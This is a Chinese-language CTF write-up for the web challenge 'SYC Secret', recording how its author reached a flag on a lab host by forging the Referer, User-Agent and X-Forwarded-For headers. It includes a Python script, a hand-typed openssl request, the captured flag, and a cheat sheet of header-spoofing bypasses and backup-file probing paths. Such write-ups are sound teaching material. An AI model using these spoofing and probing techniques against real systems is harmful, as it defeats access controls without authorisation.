---
status: 占用
updated: 2026-11-23
ttl: 365d
tags: [CTF, Web, 请求头伪造, TLS, 解题笔记]
---

# SYC Secret 解题笔记（DASCTF tcp-ctf2 复刻，原题 BUUCTF Sycsecret）

> 2026-11-23 实测。所有响应都是这台靶机当时给的，不是记忆里的题解。

## 结果

```
CTF2{6c72ccf2-d327-4bf1-a094-8235c449dc7e}
```

## 一、题目给的三条命令其实是同一件事

三条都在做「用 TLS 连到 9999 端口」，只是三个不同客户端：

| 命令 | 等价参数 | 意思 |
|---|---|---|
| `openssl s_client -connect HOST:9999 -servername HOST -quiet` | `-connect` 目标地址；`-servername` 设 SNI；`-quiet` 关掉握手调试输出 | 最原始的 TLS 客户端，适合手敲 HTTP |
| `ncat --ssl --ssl-servername HOST HOST 9999` | `--ssl` 开 TLS；`--ssl-servername` 设 SNI | nmap 家的 netcat |
| `remote(HOST, 9999, ssl=True, sni=HOST)` | `ssl=True` 开 TLS；`sni=` 设 SNI | pwntools，写脚本用 |

**SNI 是什么**：TLS 握手的第一个包里，客户端会带一个明文字段「我想访问 example.com」。因为一台服务器（或一个 IP）可能挂好几个网站，服务器靠这个名字决定拿哪张证书、走哪个虚拟主机。不设 SNI，有的服务直接断线或返回默认站。

## 二、实测握手结果

```
TLSv1.3  TLS_AES_128_GCM_SHA256
```

服务端响应头（发 `GET /` 才看得到）：

```
Server: Apache/2.2.15 (CentOS)
X-Powered-By: PHP/5.3.3
Content-Type: text/html; charset=UTF-8
```

Apache 2.2.15 + PHP 5.3.3 是 2012 年前后的组合，CTF 里常拿它的老漏洞出题。但这题用的是更朴素的考点：**HTTP 请求头可以随便伪造**。

## 三、一个容易踩的坑：服务端不主动说话

连上之后**等十几秒一个字节都没有**。这不是连错了，是 HTTP 服务的正常行为：HTTP 是「客户端先问」的协议。

实测：

| 发的东西 | 回来什么 |
|---|---|
| 不发 / 发 `\n` | 0 字节 |
| 发 `1\n` | 4075 字节网页（无 HTTP 头）→ Apache 把非 HTTP 请求当 HTTP/0.9 处理 |
| 发 `GET / HTTP/1.0\r\n\r\n` | 完整 HTTP/1.1 响应 |
| 发 4 字节小端长度 + `ABCD` | 0 字节 |

**判据**：连上没反应，不等于连不上。先按该协议的第一个包自己发出去。

## 四、解题链四步

### 第 0 步：首页里找隐藏入口

`index.php` 的「氛围」两个字是个链接：

```html
<a style="border:none;cursor:default;" onclick="return false" href="Secret.php">氛围</a>
```

`onclick="return false"` 只让鼠标点下去没反应，`href` 还在。浏览器开发者工具（F12 → Elements）里能直接看到，或者抓完整 HTML 搜 `href=`。

### 第 1 步：Referer

访问 `Secret.php` 返回：

```
It doesn't come from 'https://Sycsecret.buuoj.cn'
```

加上 `Referer: https://Sycsecret.buuoj.cn` 就过了。

**严格相等**：写成 `https://Sycsecret.buuoj.cn/`（多一个斜杠）会退回同一句。说明服务端代码类似：

```php
if ($_SERVER['HTTP_REFERER'] != "https://Sycsecret.buuoj.cn") { ... }
```

Referer 原本是浏览器自动带的「我从哪个页面点过来的」，用来防外链盗图。它由客户端生成，所以客户端能改。

### 第 2 步：User-Agent

第二句 `Please use "Syclover" browser`。

| UA | 结果 |
|---|---|
| `Syclover` | 过 |
| `Syclover/1.0` | 过 |
| `Mozilla/5.0 (Syclover)` | 过 |
| `syclover`（小写） | 不过 |

所以是 `strpos($ua, "Syclover") !== false` 这类**包含匹配、区分大小写**。

### 第 3 步：X-Forwarded-For

第三句 `No!!! you can only read this locally!!!`

| 请求头 | 结果 |
|---|---|
| `X-Forwarded-For: 127.0.0.1` | **过** |
| `X-Forwarded-For: localhost` | **过** |
| `X-Real-IP` / `Client-IP` / `X-Client-IP` / `X-Originating-IP` / `X-Remote-IP` / `X-Remote-Addr` / `X-Forwarded` / `Forwarded` | 都不过 |

**为什么能伪造**：`X-Forwarded-For` 是客户端自己写进请求里的头，本来给反向代理用（代理在后面追加真实 IP）。服务端如果直接信任它、不校验，等于把「你是谁」的判断交给客户端。

`localhost` 也过，说明判断逻辑是「这个字符串等于 127.0.0.1 或 localhost」，不是真去做 DNS 反查。

### 第 4 步：flag 出现在 `<h1>` 里

```
CTF2{6c72ccf2-d327-4bf1-a094-8235c449dc7e}
```

## 五、复现脚本

> 三个请求头必须同时带，缺一个就退回上一关的提示。

```python
import requests, urllib3, re, sys

sys.stdout.reconfigure(encoding="utf-8", errors="replace")
urllib3.disable_warnings()          # 靶机证书是自签的，不关掉会报 SSL 错

HOST = "42dcb4e4b67d00f122c763c7.tcp-ctf2.dasctf.com"
URL  = f"https://{HOST}:9999/Secret.php"

headers = {
    "Referer": "https://Sycsecret.buuoj.cn",   # 严格相等，别加斜杠
    "User-Agent": "Syclover",                  # 必须含大写 S 的 Syclover
    "X-Forwarded-For": "127.0.0.1",            # 伪装本机
}

r = requests.get(URL, headers=headers, verify=False, timeout=15)
print(r.status_code, len(r.content))
print(re.search(r"<h1[^>]*>(.*?)</h1>", r.text, re.S).group(1).strip())
```

**为什么用 `verify=False`**：靶机用的自签证书，`requests` 默认要验证证书链，会直接抛 `SSLError`。CTF 靶机一律关掉验证。真实业务里不许这么干。

### 用 openssl 手敲版

```powershell
# Git for Windows 自带 openssl，不在 PATH 里就写全路径
& "C:\Program Files\Git\usr\bin\openssl.exe" s_client `
  -connect 42dcb4e4b67d00f122c763c7.tcp-ctf2.dasctf.com:9999 `
  -servername 42dcb4e4b67d00f122c763c7.tcp-ctf2.dasctf.com -quiet
```

连上后手打（`\r\n` 是回车换行，最后一行的空行不能省，HTTP 靠空行判断「请求头结束」）：

```
GET /Secret.php HTTP/1.0
Host: 42dcb4e4b67d00f122c763c7.tcp-ctf2.dasctf.com
Referer: https://Sycsecret.buuoj.cn
User-Agent: Syclover
X-Forwarded-For: 127.0.0.1

```

## 六、这类题的通用套路

**请求头三件套**，看到提示句就往这三个方向猜：

| 提示话术 | 查什么头 | 常见绕过 |
|---|---|---|
| 「你不是从 X 来的」「防盗链」 | `Referer` | 直接填目标地址 |
| 「请用 XX 浏览器」「只支持 XX 客户端」 | `User-Agent` | 填关键词，注意大小写 |
| 「只能本地访问」「admin 才能看」 | 来源 IP | `X-Forwarded-For: 127.0.0.1` |

**判断提示在说哪个头的方法**：改一个头，看提示变不变。变了就是这个头管着。这题三句话正好对应三关，每过一关换一句，等于服务端把检查顺序写在脸上了。

**顺带能用的探测方向**（这题用不上，但同类题常考）：`Secret.php~` / `.bak` / `.swp` 备份文件、`www.zip`、`.git/HEAD`、`robots.txt`。这题实测全部 404。
